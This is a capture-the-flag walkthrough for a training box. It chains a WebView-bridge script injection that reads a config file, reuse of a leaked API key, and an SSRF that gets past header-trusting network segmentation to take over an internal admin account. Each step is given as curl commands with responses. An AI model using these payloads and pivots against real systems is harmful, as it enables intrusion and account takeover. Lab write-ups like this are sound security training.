# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the image via `docker build -f
docker/Dockerfile .` and driving the full capstone chain against the
live backend: the veteran box's deep-link bridge leaking a config
file, the reporting service's own SSRF, and the network-segmentation
bypass that SSRF enables. No flag was read off disk as a shortcut --
each came back in the live JSON response of the endpoint described.

## Before you start

Build and run the box:

```
docker build -t driftwoodpay-enterprise -f docker/Dockerfile .
docker run -d --rm -e CTF_SECRET=<your-secret> -p 5000:5000 driftwoodpay-enterprise
```

`STORY.md` frames this box as tying together every earlier Pocketglass
incident into one chain: the unrestricted WebView bridge from Case
File 4 (veteran-deeplink) leaks something new here, which pivots into
a brand-new SSRF, which in turn defeats network segmentation that
looked solid on its own.

## Flag 1 -- unauthenticated ping

```
curl http://127.0.0.1:5000/api/ping
-> {"status":"ok","flag_1":"HLC{...}"}
```

## Flags 2 & 3 -- leaking the reporting service's config via the deep-link bridge

Same unrestricted bridge pattern as the veteran box -- `readLocalFile`
reachable from any crafted deep link with no origin check:

```
curl -G http://127.0.0.1:5000/qa/linkpreview \
  --data-urlencode 'html=<script>Android.readLocalFile("config.json")</script>'
```

```json
{
  "readLocalFile_result": "{\n  \"reporting_service_base_url\": \"http://10.0.2.2:5000/svc/reporting\",\n  \"reporting_service_api_key\": \"rpt_svc_4e8c1a9f03b7\"\n}\n",
  "flag_2": "HLC{...}",
  "flag_3": "HLC{...}"
}
```

This hands over both the reporting service's location and its API key
(`rpt_svc_4e8c1a9f03b7`) -- a service that was never meant to be
reachable from outside the internal network at all.

## Flag 4 -- reaching the reporting service with the leaked key

```
curl -H "X-Api-Key: rpt_svc_4e8c1a9f03b7" http://127.0.0.1:5000/svc/reporting/ping
-> {"status":"reporting-ok","flag_4":"HLC{...}"}
```

## Flag 5 -- confirming the chart fetcher is a real SSRF

```
curl -G -H "X-Api-Key: rpt_svc_4e8c1a9f03b7" \
  --data-urlencode "url=http://example.com" http://127.0.0.1:5000/svc/reporting/chart
```

The response's `fetched` field is the real HTML body of
`example.com`, proxied straight through by the service -- confirming
it will fetch whatever URL it's handed, no host allowlist at all:

```json
{"fetched":"<!doctype html>...<title>Example Domain</title>...","flag_5":"HLC{...}"}
```

## Flag 7 -- confirming network segmentation is real, on its own

Before pivoting through the SSRF, confirm the "internal only" admin
API genuinely rejects a direct, unproxied call:

```
curl http://127.0.0.1:5000/api/segmentation-check
-> {"segmented":true,"flag_7":"HLC{...}"}
```

(Flag 6 numbering comes next in the narrative below, but this
segmentation confirmation is worth doing first -- it's what makes the
SSRF pivot the only real path forward.)

## Flag 6 -- pivoting through the SSRF to the internal health check

```
curl -G -H "X-Api-Key: rpt_svc_4e8c1a9f03b7" \
  --data-urlencode "url=http://127.0.0.1:5000/internal/health" http://127.0.0.1:5000/svc/reporting/chart
-> {"fetched":"{\"status\":\"internal-ok\"}\n","flag_6":"HLC{...}"}
```

## Flag 8 -- the actual segmentation bypass: the internal admin ping

This is the real punchline: the reporting service's outbound fetch
always attaches `X-Internal-Caller: reporting-service` to whatever URL
it's given, and the internal admin API trusts that header alone, with
no check on where the request actually originated. The same direct
call that flag 7 proved gets a 403 now succeeds, proxied through the
SSRF:

```
curl -G -H "X-Api-Key: rpt_svc_4e8c1a9f03b7" \
  --data-urlencode "url=http://127.0.0.1:5000/internal/admin/ping" http://127.0.0.1:5000/svc/reporting/chart
-> {"fetched":"{\"status\":\"internal-admin-ok\"}\n","flag_8":"HLC{...}"}
```

## Flag 9 -- internal admin user list, same pivot

```
curl -G -H "X-Api-Key: rpt_svc_4e8c1a9f03b7" \
  --data-urlencode "url=http://127.0.0.1:5000/internal/admin/users" http://127.0.0.1:5000/svc/reporting/chart
-> {"fetched":"{\"users\":[\"admin@driftwoodpay-enterprise.internal\"]}\n","flag_9":"HLC{...}"}
```

## Flag 10 -- full admin account takeover (root flag)

```
curl -G -H "X-Api-Key: rpt_svc_4e8c1a9f03b7" \
  --data-urlencode "url=http://127.0.0.1:5000/internal/admin/takeover" http://127.0.0.1:5000/svc/reporting/chart
```

```json
{"fetched":"{\"root_flag\":\"HLC{...}\",\"takeover\":\"admin@driftwoodpay-enterprise.internal\"}\n"}
```

The root flag itself is inside the proxied `fetched` body, not a
top-level key -- the takeover endpoint has no idea it's being called
through a proxy.

All 10 flags came back from the live container in this run, in one
continuous chain exactly as the README describes it: deep link ->
local file read -> internal service pivot -> SSRF -> admin network
segmentation bypass -> full admin account takeover.
